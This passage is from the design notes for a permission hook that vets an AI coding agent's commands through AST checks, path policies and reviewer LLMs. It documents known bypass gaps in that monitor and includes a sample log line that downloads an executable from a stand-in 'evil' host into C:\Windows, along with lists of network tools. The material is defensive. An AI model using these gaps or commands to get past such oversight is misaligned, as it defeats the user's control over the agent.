  certifies every statement via `Test-SafeAst`; all safe ⇒ one synthetic
  `'(safe expression)'` sub-command which resolves allow immediately.

### 5.3 Redirection (`Test-RedirectionTarget`)

fd redirects (`2>&1`) and here-strings → allow, no filesystem effect.
`>` / `>>` → target through `Resolve-PathPolicy` (§4 ladder). The redirect
result is a pseudo sub-result (`MatchedPattern="redirection-target"`), excluded
from LLM numbering/scope counts. Known limitation (H5, accepted): `%SystemRoot%`/
`$env:` forms are not expanded and canonicalize as CWD-relative (the LLM stage-2
guard refuses to suppress those shapes — §8.7).

### 5.4 Path branch (file tools)

Tools in `path_tool_mapping` never reach command classification: every mapped
path (all of them for `[*]` array payloads) goes through `Resolve-PathPolicy`;
worst-case wins; extraction failure or empty list → ask (fail-safe, no content
heuristics). `edit_files`/`apply_patch` payloads embed paths in patch *text*
(not JSON fields) and still need bespoke extraction (flagged; today they fall
back to generic handling).

### 5.5 AST-as-arbiter + safe expressions

**Activation:** final decision ask AND every blocker has no `MatchedPattern`
(unknown fallback only — known modifying and redirect blockers bypass it) AND
the call is not arbitration-locked-out (the Step 0a stdin gate firing locks
arbitration out for the whole call — a stdin-carrying command can never be
certified by body analysis).
**Arbitration:** re-parse the whole line (dual-view `CommandAst` union for
PowerShell so a bash-view-detected line still arbitrates); every `CommandAst` must resolve ALLOW
(directly, or as a wrapper whose inner commands all allow —
`Resolve-AsArbiter` returns the resolved **tier**, worst-tier-wins across inner
commands via `Merge-WorstTier`: `strictness_gated` > `read_only` > `''`); then
every statement must pass `Test-SafeAst` (commands pre-approved via the allowed
set). Conclusive ⇒ allow, reason `read-only (PowerShell AST arbitration)`, and
the arbiter-resolved tiers are **stamped back** onto still-untiered sub-results
(G5 fix — so the LLM merge sees the wrapper's true tier, §8.6).
Not conclusive ⇒ the original ask stands, unchanged.

**`Test-SafeAst` certification table:**

| Node | Safe when |
|---|---|
| AssignmentStatementAst | LHS is a variable (or index/array of one) AND RHS safe (a property SET like `[Console]::Title='x'` is a side effect ⇒ unsafe) |
| Hashtable/ArrayLiteral/Paren/Array/SubExpression | all children safe |
| StatementBlockAst / ScriptBlockAst / ScriptBlockExpressionAst | all body statements safe (recursive; covers `-replace` operator scriptblocks) |
| String/ExpandableString (nested safe), Variable, Constant, Type | always |
| MemberExpressionAst (property READ) | target safe |
| InvokeMemberExpressionAst | target safe AND args safe AND (instance call: name ∈ `dotnet_method_allowlist`) OR (static `[Type]::Method`: qualified name ∈ `dotnet_static_method_allowlist`) |
| ConvertExpressionAst (casts) | child safe |
| Binary/UnaryExpressionAst | operands safe (PS7 `PipelineChainAst` / `TernaryExpressionAst` walked explicitly — never assumed safe) |
| CommandAst | its extent text ∈ allowedCommands; every `CommandElements[0..]` element is walked (a bare `CommandParameterAst` such as `-Property x` is unsafe) |
| UsingExpressionAst | **never** (executes in the caller's scope) |
| Throw/Exit/Return/Break/Continue statements | **never** (control flow is a side effect) |
| Variable assignment to a provider/env path | **never** unless the target is a literal `env:` name not matched by `denied_env_vars_regex` |
| `ForEach-Object` with a reachable `-MemberName` | member name must be ∈ `member_name_allowlist` (StaticParameterBinder resolution) |
| FileRedirectionAst | **never** (redirects belong to Test-RedirectionTarget) |
| ParamBlock / CleanBlock | all statements safe (recursive) |
| anything else | unsafe |

### 5.6 Stdin-consumer gate (v6 Slice 1b)

A command that FEEDS a script/text to an interpreter via stdin is not
certifiable by body analysis — the executed content is whatever the pipe
carries. Step 0a of `Resolve-Command` therefore asks when a stdin source
(`|`, `<<` heredoc, `<<<` here-string, `<` file, `<&` dup) reaches a consumer,
with inheritance through `-c` / `-Command` / `/c` wrapper layers. Details:

- **Script operand checked FIRST** — `pwsh -File x.ps1 < in` asks on the script
  rule before any stdin reasoning; `pwsh --noexit` / `-noe` override the
  stdin-interactive assumption; `cmd /k` is treated as interactive.
- **`STDIN_PROGRAM_SINKS`** (closed list incl. `diskpart`, `wmic`, `netsh`,
  `dc`, `tclsh`, `irb`, `at`, ...) ⇒ always ask, no literal-content carve-out.
- **`DATA_STDIN_CONSUMERS`** (closed list, e.g. `sort`, `wc`, `findstr`) ⇒
  allow when the piped source itself allows.
- **Interpreter + literal stdin** (`python - <<'EOF' ... EOF` with a literal
  here-doc) ⇒ the literal body is certified through the normal path (Python
  via `py_ast_check.py`, PowerShell via the AST path) instead of asking.
- When the gate fires, **arbitration is locked out** for the whole call (§5.5).

### 5.7 Inline Python certification (v6 Slice 3)

`python -c <snippet>` / `python - <<EOF` bodies are certified by
`src\py_ast_check.py` (spec §3.5): two-pass validation, strict node whitelist,
dunder guard, reference gate (every name must resolve to a whitelisted module
or local binding), module-data longest-prefix rule, instance-method gate, CWD
stdlib-shadow scan (a local `*.py` shadowing a stdlib module ⇒ refuse), exact
allowlist constants (zero `ModuleType`/wildcard entries). The interpreter is
resolved by `Get-PythonInvocation` (must match a
`safe_expressions.python.trusted_interpreters` regex; `-I -B` isolation
required when `require_isolated`; `-i` inspect-guarded). Budgets:
`max_checks_per_command`, `max_code_bytes`, `timeout_ms`. Any error, timeout,
non-zero exit, or unparseable verdict ⇒ ask (fail-closed). Tests mock the
checker via the `$script:PyAstCheckOverride` seam; unit tests are
`test\config\ast-cli-python\test_py_ast_check.py`.

---

## 6. Strictness-gated tier (current state)

- `strictness_gated` is the middle tier: allow in normal/loose, ask in strict
  (per-domain override possible via `commands.<Domain>.modifying_strictness`,
  consulted only when global is normal; no per-domain strictness ships by
  default, so default behavior = normal everywhere).
- Entries carry `risk` — reported when they prompt in strict.
- The gated tier is the user's **accepted-risk bucket**: phase II/III of the
  LLM feature build directly on it (§8).
- Note: `git rev-parse` lives in `read_only` (user ruling 2026-08-02 — it is
  read-only; an earlier migration had it gated).

---

## 7. Logging and audit

- Daily files per IDE under `log_file_path` (default `~/.pretoolhook/`):
  `yyyy-MM-dd.<ide>.log` (human) and `yyyy-MM-dd.<ide>.records.jsonl`
  (machine: `{ received_at, raw, ... , llm? }`).
- `.log` entry: timestamp, IDE, tool, decision, elapsed; reason; the exact
  command in `[[[ ]]]` markers; `[SKIP]`/`[UNKNOWN_TOOL]` forms for the STEP 0
  outcomes; LLM reconciliation block when a check happened (§8.8).

---

## 8. LLM second opinion (`llm_second_opinion`)

Phases I–III merged into the current design. Purpose: a second pair of eyes —
for in-scope command blocks, an LLM (OpenAI-compatible local gateway)
independently classifies the block; the local merge **suppresses** flags that
land on the user's accepted-risk tier and **vetoes** everything else. The LLM
can escalate to ask but **never downgrades** a local ask (injection-safe by
construction).

### 8.1 Scope gate (`Test-LlmReviewScope`)

Applies only to full-pipeline command results (D8). Out of scope: skipped/
unknown tools, empty `Command`, empty `SubResults` (fast-path trusted/untrusted
gate hits and path-branch results have no SubResults — **trusted_pattern allows
never reach the LLM; accepted bypass, user ruling 2026-08-02**), and the
`redirection-target` pseudo-entry is excluded from the count.

| Level | In scope |
|---|---|
| `all` | every full-pipeline result |
| `complex_commands` | real sub-command count ≥ `complex_min_subcommands` (default 2) |
| `complex_remote` | complex AND ≥1 `remote_indicators` regex matches any sub-command text **or the full original command text** (wrappers survive only in the original text — that's how `Invoke-Command.*-ComputerName` works) |

Default remote indicators: aws, kubectl, helm, terraform, ssh/scp/sftp, docker,
curl/wget, Invoke-RestMethod/irm, Invoke-WebRequest/iwr, Enter-PSSession,
New-PSSession, `Invoke-Command.*-ComputerName`. **Git is local.**

### 8.2 Call shape

`POST {base_uri}/v1/chat/completions`: `model`, `messages` (system+user),
`temperature` (0.0), `max_tokens` (16), `seed: 0`; `Authorization: Bearer` only
when `api_key` non-empty; timeout `Ceiling(timeout_ms/1000)s`. The **full
original command text** (≤8000 chars) plus (attributed mode) the numbered
sub-command list are sent. Mock env `PRETOOLHOOK_LLMREVIEW_MOCK` short-circuits
before any HTTP: `modifying|read-only|garbage|down|idx:|idx:2|idx:1,2|idx:0`
(`idx:*` routes attributed JSON through the REAL parser; unknown values throw).

### 8.3 Prompts (model-agnostic; definitions unchanged since phase I)

System message carries rules + few-shot + output contract; user message is only
`<command_block>…</command_block>` + (v2) `<sub_commands>1. … 2. …</sub_commands>`.
V1 contract: one bare token `true`/`false`. V2 contract (when
`attributed_verdicts: true` AND a numbered list exists):

```text
{"modifying": []}        - every numbered sub-command is read-only
{"modifying": [2]}       - sub-command 2 is modifying
{"modifying": [1, 2]}    - several are modifying
Use index 0 for anything modifying that is NOT in the numbered list
(for example a redirect target or an unlisted nested command).
No reasoning. No markdown. Emit the JSON immediately.
```

The numbered list is EXACTLY the scope's sub-commands (P2) — same array feeds
prompt and lookup, so mismatch is impossible by construction. The POC script
(`C:\git\cc\deepseek-tester\api-gateway-caller.ps1`) mirrors both prompts.

### 8.4 Layered verdict parser (`ConvertTo-LlmVerdict`, `-SubCommandCount`)

1. Bare token `true`/`false` → modifying/read-only (unattributed; Indices=$null).
2. Whole-response JSON with `modifying` array → strictly validated: IList of
   integers, each `0..SubCommandCount`; `null` array ~ empty; empty ⇒ read-only;
   any violation (out-of-range, decimal, negative, alpha) ⇒ **unusable**.
   Phase-I verdict-ish keys (`verdict`/`classification`/`decision`/`answer`)
   accepted for back-compat.
3. Last non-empty line rescue (bare token or the JSON) ⇒ same handling,
   `Recovered=$true`.
3.5. **Whole-response scan — chatty-model rescue** (2026-08-04). A/B/C live
   testing showed BOTH glm-5.2 and deepseek-v4-flash ignore the output contract
   under load and glue the answer to analysis prose (`...read-only.{"modifying":[]}`,
   `{"modifying":[]}{"modifying":[]}`, `...modifying.true`, `truetrue`), so Layer 3's
   last-line rule can't see it. The correct answer is present ~100% of the time, so:
   - **3.5a** scan the whole response (via `ConvertFrom-BalancedJsonObject` — a
     character scanner, NOT regex, that handles nested braces/strings/escapes;
     step 5B of the generic LLM-JSON-repair pipeline) for the LAST schema-valid
     `{"modifying":[...]}` object; last-to-first prefers the model's final answer
     when it emits the JSON twice.
   - **3.5b** last bare `true`/`false` token anywhere (V1 binary contract only;
     `LastIndexOf` picks the final token; handles glued and doubled tokens).
   Both return `Recovered=$true`. Schema validation (step 5A) is the existing
   `Test-ModifyingArray` (one key + bounded int array — no JSON-schema library
   needed). Repair-prompt (a second LLM round-trip) is deferred: extraction alone
   closes the gap at zero quota and no added latency.
4. Anything else ⇒ `unusable` — NEVER mapped to a verdict.

Verdicts: `modifying | read-only | unusable | down` (down = unreachable/timeout/
HTTP error/mock `down`).

### 8.5 Merge v2 (in-scope only)

| Local | LLM | Final |
|---|---|---|
| allow | read-only | allow (agree) |
| ask | any verdict | ask (agree / disagree-kept-ask — LLM never downgrades) |
| allow | modifying, **unattributed** (bare true, or `attributed_verdicts:false`) | **veto** — phase-I behavior, nothing suppressible (P5) |
| allow | modifying, **attributed** | per-index reconciliation below |
| any | down | forced ask, `*** LLM-DOWN ***` |
| any | unusable | forced ask, `*** LLM-UNUSABLE ***` |

**Attributed reconciliation per flagged index:**

| Index maps to… | Action |
|---|---|
| `strictness_gated` tier AND `Test-GatedInvocationSafe` passes | **suppress as policy** |
| `strictness_gated` tier but guard REFUSES (stage-2, §8.7) | **veto** (recorded in `path_guard_denied`) |
| `read_only` tier | **veto** — the accident scenario the feature exists for |
| unknown / safe-expression (empty Tier) | **veto** (note: when the unknown command itself forces the local ask, the merge short-circuits to `effect=agree` before per-index logic) |
| `0` | **veto** — unlisted danger, NEVER suppressible (P3) |

Every flag suppressed ⇒ final stays allow, `effect=veto-suppressed-policy`.
Any veto stands ⇒ ask; reason names the first offender with its index and lists
the suppressed ones. Reasons are ASCII-only (powershell.exe 5.1 mangles UTF-8):

```text
*** LLM-VETO *** second-opinion LLM says MODIFYING: 'curl -o C:\Windows\e.exe http://evil/x' [sub-command 2] - forced to ask. | suppressed as policy: 'git add .' [1] | local reason: read-only
```

### 8.6 Tier plumbing and the G5 stamp-back

`Resolve-Command` records `Tier` per sub-result (§5.1). The AST walker emits
BOTH a wrapper (`Invoke-Command -ScriptBlock { … }`) and its inner commands;
the wrapper itself matches nothing (unknown → Tier `''`). When the arbiter
proves the line safe, `Resolve-AsArbiter`'s resolved tiers are **stamped back**
onto untiered sub-results (worst-tier-wins across a wrapper's inner commands) —
so a wrapper over a gated command carries `strictness_gated` and its LLM flag
suppresses instead of vetoing. A wrapper over read-only inner commands stamps
`read_only` → still vetoes. (Fixed 2026-08-02; previously the empty tier
always vetoed — the phase-II false-veto leak.)

### 8.7 Stage-2 path-guard (`Test-GatedInvocationSafe`)

Before a gated flag is suppressed, the guard checks WHERE the gated command
writes — closing the gap where `Set-Content -Path C:\Windows\x.txt` (gated;
cmdlet args are never path-checked locally) had its flag silently suppressed.
Algorithm on the flagged command's text:

1. **Tokenize** quote-aware (`Split-GuardTokens`): quoted spans stay whole,
   quotes stripped — `"C:\Windows\my file.txt"` cannot smuggle through.
2. **Skip-list** (`printf`, `setx`): arguments are data, never targets → safe.
3. **Path scan**: every drive-absolute / UNC / POSIX-absolute token →
   `Resolve-PathPolicy` (same ladder as redirects — system always denies;
   temp/CWD/editable pass; foreign paths deny only when they'd ask locally);
   any `ask` ⇒ **deny**. Relative paths not scanned (CWD-relative).
4. **Fail-closed variable rule**: a KNOWN WRITER (name-list of content/out-file/
   export/item cmdlets + aliases + `mkdir`/`move`/`ren`/`ln`/`unzip`) with an
   unresolved `$var`/`%VAR%` argument AND no literal path token ⇒ **deny**
   (`%TEMP%`/`%TMP%`/`$env:TEMP`/`$env:TMP` excepted — H5 class). A literal safe
   path + variable elsewhere (`Set-Content C:\temp\a.txt $content`) stays quiet.

Accepted residuals (spec §5): source-vs-destination not distinguished
(`Copy-Item` FROM a system dir vetoes — conservative noise, user-approved);
writer with a literal SAFE path plus a variable TARGET slips; POSIX system
paths canonicalize to drive form on Windows (pre-existing engine behavior);
lone single-command blocks never reach the LLM at `complex_*` levels.

### 8.8 Reconciliation logging (user requirement)

Shared formatter `Format-LlmLogBlock` (Logger.ps1) — identical output in
production `.log` and in the fixture runner's per-run log
(`c:\temp\pretoolhook-llm-review-testlogs\llm-review-run-<ts>.log`):

```text
  LLM-SENT      : [ 2 subcommand ] | model=deepseek-v4-flash timeout=30000ms | [1] git add . | [2] curl -o … (each ≤120 chars)
  LLM-RECV      : '{"modifying":[1,2]}' (4820ms, recovered=false) -> verdict=modifying indices=[1,2]
  LLM-LOCAL     : decision=allow (read-only); tiers: [1]=strictness_gated [2]=read_only
  LLM-RECONCILE : flagged=[1,2] suppressed=[1](strictness_gated) veto=[2] path-guard denied: [2] -> FINAL: ask
```

(The `[ N subcommand ]` prefix — also present on the out-of-scope one-liner
`LLM: [ N subcommand ] | in_scope=False | level=… | reason=… | verdict=not_called …`
— records how many sub-commands the engine produced, so `complex_min_subcommands`
threshold tuning is auditable from the log alone. The out-of-scope line ALSO
carries `level=` (the configured scope level) and `reason=` (the scope gate's
explanation, e.g. `complex but local-only` / `only N sub-command(s) (< min)`) so
the log alone explains WHY the LLM was skipped — user requirement 2026-08-04.
`path-guard denied:` appears only when the stage-2 guard
refused a gated flag; `(mock)` marks injected verdicts.) Out-of-scope keeps the phase-I one-liner;
disabled logs nothing. JSONL `llm` object: `enabled, level, in_scope,
scope_reason, sub_command_count, remote_match, sent, tiers, local_decision, local_reason,
timeout_ms, verdict, recovered, latency_ms, indices, mocked, error,
raw_excerpt, flagged, suppressed, path_guard_denied, effect, model`.

### 8.9 Config block and validation

```jsonc
"llm_second_opinion": {
  "enabled": true,                        // master switch; block absent or false ⇒ complete no-op
  "level": "complex_remote",              // all | complex_commands | complex_remote (bad value ⇒ Load-Config throws)
  "base_uri": "http://127.0.0.1:3030",
  "model": "deepseek-v4-flash",           // required non-empty when enabled
  "api_key": "",
  "timeout_ms": 30000,                    // >0; hard cap becomes timeout_ms+2000 when enabled
  "temperature": 0.0,                     // 0.0-2.0
  "max_tokens": 64, // >1; attributed JSON answers are longer than a bare token
  "complex_min_subcommands": 2,           // int >= 1
  "attributed_verdicts": true,            // bool; false = phase-I binary contract end-to-end (per-model fallback)
  "json_mode": false,                     // bool (2026-08-03): response_format json_object on ATTRIBUTED calls
                                          // (hard fix for models that answer with prose -> unusable); gateway-dependent
  "remote_indicators": [ /* optional; compiled list replaces the 8.1 default */ ]
}
```

The V2 system prompt was hardened 2026-08-03 after BOTH glm-5.2 and
deepseek-v4-flash ignored the contract on simple commands and answered with
analysis prose (`Let me analyze these sub-commands...`) -> unusable ->
fail-closed ask. Hardening: the OUTPUT CONTRACT block moved to the end
(recency), a first-character rule (`'{'` only, also repeated as a user-message
suffix after the command block), and one NEGATIVE EXAMPLE marked wrong.
Combined with `json_mode: true` (API-level JSON constraint) this is the
compliance lever; the live runner exposes `-JsonMode` / `-LegacyPrompt` for
A/B comparison of plain vs hardened vs hardened+JSON.

Optional-block pattern: absent => skip silently; present => validate everything
even when disabled (bad values surface immediately); invalid => throw fail-closed.

### 8.10 Error handling and posture

| Failure | Behavior |
|---|---|
| gateway unreachable / timeout / HTTP error | `down` → forced ask (`*** LLM-DOWN ***`, tells the user how to disable) |
| 200 but unparseable / invalid indices | `unusable` → forced ask (`*** LLM-UNUSABLE ***`, raw excerpt ≤120 chars) |
| config validation error | Load-Config throws → exit 2 (fatal path) |
| disabled / block absent | zero overhead beyond a `$null` check |

Posture: false vetoes cost a prompt (safe; the disagreement stats in JSONL
expose the rate); prompt injection can only suppress a veto, never create an
allow the local engine didn't produce; index `0` cannot be suppressed. A model
that can't honor the attributed contract flips `attributed_verdicts` to `false`
(decided per model by the opt-in live suite).

### 8.11 Third-opinion LLM pair (`llm_third_opinion`, 2026-09-30)

A second endpoint consulted with the **identical prompt/sampling** in parallel
(`[powershell]::Create()` runspaces — host-proof on 5.1 and pwsh 7; the request
body is built on the main thread, the worker script never touches `$script:`
state). Wall-clock ≈ `max(t1, t2)`; LLM2's timeout is clamped to
`min(llm2.timeout_ms, llm1.timeout_ms)` at compile (`EffectiveTimeoutMs`), so
the pair can never exceed LLM1's budget and the hook hard cap is unchanged.

Decision rules (spec `2026-09-30-llm-third-opinion-design.md`, D1–D16):

- **Armed** = this block enabled AND `llm_second_opinion` enabled AND in scope
  (D1). Not armed ⇒ every path byte-identical, no `llm2` member in records.
- **Compare BEFORE suppression** (D5): the two raw parsed verdicts (token +
  index SET — order-insensitive, deduped; one-sided indices ⇒ disagree,
  fail-closed, D4) are compared first; **disagreement ⇒ unconditional forced
  ask** (`*** LLM-DISAGREE ***`, `effect=llm2-disagree`, contested part names
  the differing sub-command) — it also overrides a veto-suppression.
- **Agree / LLM2 down** ⇒ LLM1 drives today's merge exactly as before.
  **LLM1 down** ⇒ today's fail-closed ask + an LLM2 FYI note (no authority).
- **check_blindspot consults** get an FYI note only, never a decision change (D9).
- **R2 all-trusted/editable skip** stamps `compare=skipped-trusted-editable`
  (D14); **LLM1 disabled + LLM2 enabled** ⇒ the LLM is skipped and a dedicated
  skip-note line is logged, `compare=skipped-primary-disabled` (D3/D13).
- `compare` enum: `agree | disagree | llm1-down | llm2-down | out-of-scope |
  skipped-trusted-editable | skipped-primary-disabled`. Only `enabled`,
  `base_uri`, `model`, `api_key`, `timeout_ms` are LIVE; every other key is
  accepted-but-ignored (LLM1's values decide scope + prompt for BOTH models —
  the identical prompt is what makes the A/B fair) yet still schema-validated.
- Logging: SENT line gains `model2=… timeout2=…ms`; new `LLM2-RECV` line;
  RECONCILE gains `llm2-agree | ` / `llm1-down | ` / `llm2-down (proceeded on
  LLM1) | ` prefixes; records gain the `llm.llm2` sub-object.
- Tests: `test/config/llm-third-opinion/` (28 cases + 8 config preflights, mock
  env `PRETOOLHOOK_LLMREVIEW_MOCK2`, unset ⇒ falls back to MOCK = agree, D12)
  and the real-socket pair cases in `test/config/llm-review/http/test-llm-pair.xml`
  (mock server scripts per-model responses via `BodyByModel`).

---

## 9. Testing architecture

**Rules:** tests NEVER use the live root `config.json` — every suite runs
against a fixture config beside its test file. Tests never call a live LLM
(mock env or local mock server only; the live suite is opt-in, user-run, ~2k
tokens). The ~1000-case core suites are never extended for new features — new
features get isolated fixtures.

**Core suites** (`test/config/live/`, run via `src/Run-AllTests.ps1`, fixture
copy of the root config synced on demand by `Sync-Fixtures.ps1`, which REFUSES
to sync while the root has the LLM enabled or non-normal strictness):
`test-cases.xml` (742), `test-cases.strictness-gated.normal.xml` (48),
`test-cases.strictness-gated.strict.xml` (49),
`test-cases.trustedpattern-strict.xml` (6, `-Cwd C:\git\repo -Strictness
strict` — the `multi_replace_string_in_file` array-payload cases, which need
the full ladder because no intercepted tool carries an array of paths),
`test-cases.trustedpattern.xml` (68, `-Cwd` pinned; file-tool cases use
`insert_edit_into_file`, the only still-intercepted single-path file tool),
`test-cases.redirect-strict.xml` (25, `-ConfigPath
config.strict.json`), `test-fullpipe.xml` (32, spawns the real Hook.ps1).
Plus `test-cases.codex.ps1` (17 unit tests: Detect-IDE + Format-Output).
Current totals: **Run-AllTests 1706/1706 (powershell.exe 5.1 AND pwsh 7),
sandbox 938/938, codex 17/17.**

**v6 fixture suite** (`test/config/ast-cli-python/`, `Run-Tests.ps1`): the
red/green TDD suite for the v6 redesign (slices 0.5/1a/1b/1c/2/3) — meta-runner
checks, `-Ctx` source scans, `test_py_ast_check.py` unittest, and XML suites
(`test-cases.domain.xml`, `test-cases.stdin-gate.xml`, `test-cases.ps-safety.xml`,
`test-cases.wrappers.xml`, `test-cases.cli-tools.xml`, `test-cases.python*.xml`,
generated trusted/bounds XMLs). Runs under BOTH runtimes; never loads the repo
root config. `$script:PyAstCheckOverride` is the python-checker mock seam.

**Bash AST suite** (`test/config/bash-ast/`, `Run-Tests.ps1 -Slice S0..S7`): the
red/green TDD suite for the bash AST classifier (design slices S0–S7). Fixture
configs per slice (`config.s6.json` etc., never the root config) + a Python
contract suite (`test_bash_ast.py`, 69 golden cases run by the dedicated venv
`$HOME/.pretoolhook/venv-bash-ast`). The custom suite is registered in
`Run-AllTests.ps1` (101 checks: S0–S7 structural/config checks + XML cases) and
runs under BOTH runtimes. `test/live/config.json` and `config.strict.json` stay
pinned to `classifier: "legacy"` forever (Sync-Fixtures.ps1 re-pins them and
REFUSES to sync otherwise) so the ~1000-case live expectations stay stable while
the shipped root config runs `classifier: "ast"`. Suites with unresolved cases
stay pinned legacy by design (design §8.12.5 item 3).

**Sandbox** (`test/config/test-strictness-gate/`, `Run-Tests.ps1`): the all-gated
reference config + suites (normal/strict/trustedpattern/redirect-strict);
kept deliberately divergent from live.

**LLM fixture** (`test/config/llm-review/`): own config (gated Git add/commit,
Set-Content, Copy-Item, printf, mkdir; minimal `system_paths` — required or the
compiled regex matches nothing). Runner `Run-Tests.ps1 -XmlPath`:
- `test-cases.p2.small.xml` (default): 24 checks = 10 cases + 14 pre-flights
  (2 config-rejection + 12 parser units).
- `test-cases.p2.large.xml`: 78 checks = 64 cases in 7 groups (suppression
  matrix, levels, fallback/malformed, effects/log/reason, scope/numbering,
  attributed-off regression, G7 stage-2 path-guard).
- `test-cases.xml` (phase I): 32 checks, regression.
- `http/Run-LlmCallTests.ps1`: 30 checks against a local HttpListener mock
  server — proves the real HTTP path incl. a spawned Hook.ps1 (zero quota).
- `http/test-llm-pair.xml` (inside the 30): 3 pair cases — the ONLY offline
  proof of the real parallel runspace dispatch (server scripts per-model
  responses via `BodyByModel`, asserts both models arrive).
- `http/Run-LlmLiveTests.ps1`: **opt-in, real gateway, ~2k tokens**; the
  `Live-Attr-*` cases measure a model's index compliance and decide production
  `attributed_verdicts` per model.

**Pair fixture** (`test/config/llm-third-opinion/`, suite `llm-third-opinion.llm`):
28 LT3 cases + 8 config preflights (64 checks) run by the llm-review runner with
`config.pair.json`; LLM2's verdict injected via `PRETOOLHOOK_LLMREVIEW_MOCK2`
(unset ⇒ falls back to MOCK = agree, D12). Design
`specs/2026-09-30-llm-third-opinion-design.md`.

Every fixture runner writes per-run reconciliation logs to
`c:\temp\pretoolhook-llm-review-testlogs\llm-review-run-<ts>.log` via
`Format-LlmLogBlock` (same shape as production `.log`).

**TDD conventions:** RED proof names the exact expected failures; byte-identical
differential for engine changes; probes/scratch under `temp/` (untracked);
user scratch files (`config - Copy*.json`, `debug/`) stay untracked.

---

## 10. Agent command guidelines (R1–R7, prevention-only)

The hook's verdict is one-way (no feedback loop), so agents are taught
hook-friendly FORMS (canonical copy lives in the user's global CLAUDE.md):
R1 no heredocs (write files with the file tool) · R2 multi-line git messages =
repeated `-m` · R3 no `powershell.exe -Command` blobs · R4 no `cmd //c`
wrappers · R5 one quoting layer · R6 one command per line, short linear
pipelines · R7 known-gap commands run plainly and always prompt
(`python -c`, `powershell.exe -File`, some `adb` forms, interactive TUI).

Companion artifacts: `docs/agent-command-guidelines/` (guidance.md + skill +
install matrix). The gap-fill that accompanied the guidelines added config
entries for `gradlew`, `adb`, `unzip`, `javap`, `gh`, `net share`, `sc qc`,
`git worktree`, `git tag -a` (most now in the gated tier per §6).

---

## 11. Superseded / dropped design items (do NOT resurrect)

| Dropped item | Superseded by / why |
|---|---|
| `commands.json` runtime file, glob `patterns`, `dry_run_flags` | `config.json` with auto-anchored regex (2026-05-15 era) |
| `test-cases.adhoc.xml` | merged into the main suite; file deleted (test consolidation) |
| Exit code 2 for ask decisions | exit-code contract: ask ⇒ 0; 2 = fatal only (Claude Code ignores JSON on exit 2) |
| `tool_name_mapping` object form `{field, type}` | dot-path strings + `[*]` array walk |
| Domain-marker additions for `& {`, `@{`, `::`; VerbNounRegex anchor change | the AST-as-arbiter — markers were whack-a-mole; anchor change caused regressions (design-revision analysis §3.5) |
| Original `Test-SafeAst`: .NET calls blanket-safe; ScriptBlockAst blanket-unsafe | allowlisted .NET (instance name-only + static type-qualified); recursive scriptblock certification — the two critical safety holes |
| Resolver Step 0b "empty-RHS assignment ⇒ allow" patch | arbiter covers `$key='...'` via whole-line re-parse |
| Path entries inside trusted/untrusted_pattern (roots, traversal, system dirs) | retired by the path branch: `system_paths`/`editable_paths`/CWD + canonicalization (D3). Kept: legacy `trusted_stuff` scaffolding + the command-side untrusted exe pattern |
| `C:\git` as trusted root | CWD-only writability (path-branch D5) |
| Exe-guard on the WRITE side inside editable roots | location-only (path-branch D4); execution stays guarded command-side |
| `Invoke-Command` explicit read_only entry overriding `Invoke-*` verb | wrappers are unwrapped + arbitrated; the wrapper itself resolves unknown and is rescued by the arbiter when safe (current behavior — the old table row is gone from config) |
| Phase-I-only binary merge | attributed verdicts + suppression (P1–P5); binary kept only as the `attributed_verdicts:false` fallback |
| Phase-I testing workaround (`global_modifying_strictness: strict` to make local/LLM agree) | obsolete — suppression makes normal mode usable (only needed if `attributed_verdicts:false`) |
| Stage-1 always-safe guard (`Test-GatedInvocationSafe` stub) | stage-2 path-guard implemented (§8.7) |
| "G5 documented behavior: AST-wrapped gated commands veto" | fixed by tier stamp-back (§8.6) |
| trusted_pattern / untrusted_pattern LLM coverage | **dropped per user ruling 2026-08-02** — exception lists are normally empty; gate hits never reach the LLM (accepted bypass) |
| Using trusted_pattern to carve LLM-guard exceptions | rejected — whole-command gate bypasses decomposition AND redirect checks (H1/H2 class); exceptions live inside the guard's skip-list |
| Audit fixes H1–H6 (engine-side) | parked by user 2026-08-02; H1/H2 remediated in config (trusted_pattern cleanup, sign-off entry removed) |
| `git rev-parse` in strictness_gated | user moved it back to read_only 2026-08-02 (it is read-only) |
| dotnet DISALLOW list | rejected — unlisted methods already fail closed; the allowlist IS the gate (revisit only if wildcards are ever added) |
| `response_format` JSON-mode flags; self-consistency voting (n=3); parallel LLM launch; per-sub-command LLM calls | YAGNI (phase-I/II specs §12/§13) |
| Per-domain strictness for the path policy | path policy stays global (L4) |
| Positional per-cmdlet target-arg table for the stage-2 guard (options 1/3) | user rejected — interleaved flags break position maps; generic token scan chosen (§8.7) |
| Old file names: lowercase domains (`powershell`, `dos`), `test-cases.*` at repo root | domains are DOS_CMD/PowerShell/…; suites live under `test/config/live/` |
| Pipe split restricted to powershell/linux/dos_cmd + paren-blind AWS flag strip (silent auto-allow of commands hidden in `( … )` subexpressions or non-shell pipeline tails) | fixed 2026-08-02 (all-domain pipe split + paren-group extraction + `(`-guard; Decomp-ParenPipeline group pins it) |
| Legacy regex splitters as the bash-domain decomposition path | `Split-BashTopLevel` (v6 Slice 1a): non-leading lone `&`, bash `\'` / `$'...'`, heredoc/`<<<`/`<` metadata all handled; legacy splitters kept only smart-quote-aware as fallback |
| Single-view domain detection (a PS-shaped line misrouted to linux/dos) | `Get-CommandViews` dual views + `Test-IsPowerShellCmdletName` (104-entry `$script:StandardPsVerbs`) + `$script:PsAliasCanonical` / `$script:PowerShellOnlyAliases` (v6 1a) |
| Inline `python -c` / here-doc bodies classified as one opaque unknown command | `py_ast_check.py` AST certification (§5.7) with trusted-interpreter + isolation gates (v6 Slice 3) |
| `git -c <any-key>` blanket read_only / blanket ask | `-c`/`--config-env` `regex_outside` allowlist of provably-safe config keys; everything else ask (v6 Slice 2/4 config) |
| Broad `^bash$` / `^sh$` / `^env$` read_only entries | narrowed (v6 Slice 4): bare shells without a script operand stay unknown-ask; `env` only peels as a wrapper |
| `Invoke-Expression` / `iex` / `Set-Alias` unregistered-verb allow | explicit `^Invoke-Expression\b` / `^iex\b` / `^Set-Alias\b` modifying entries (v6 Slice 4 config) |
| File tools `create_file` / `replace_string_in_file` in the live fixture posture | user commit 6b85d4c moved them intercept→gated; the trusted-pattern suite repointed to `insert_edit_into_file` (still intercepted) and moved the `multi_replace_string_in_file` array cases to `test-cases.trustedpattern-strict.xml` (strict mode runs the full ladder) — v6 Slice 4 drift resolution |
| Case-insensitive `@{}` hashtables for parameter maps | `[Dictionary[string,object]]::new([StringComparer]::Ordinal)` in `Get-ShellParameterMap` — `git -c k=v -C "C:\Program Files\repo"` was false-asking because `-C` collided with `-c` (v6 Slice 2 latent bug, fixed in Slice 4) |

---

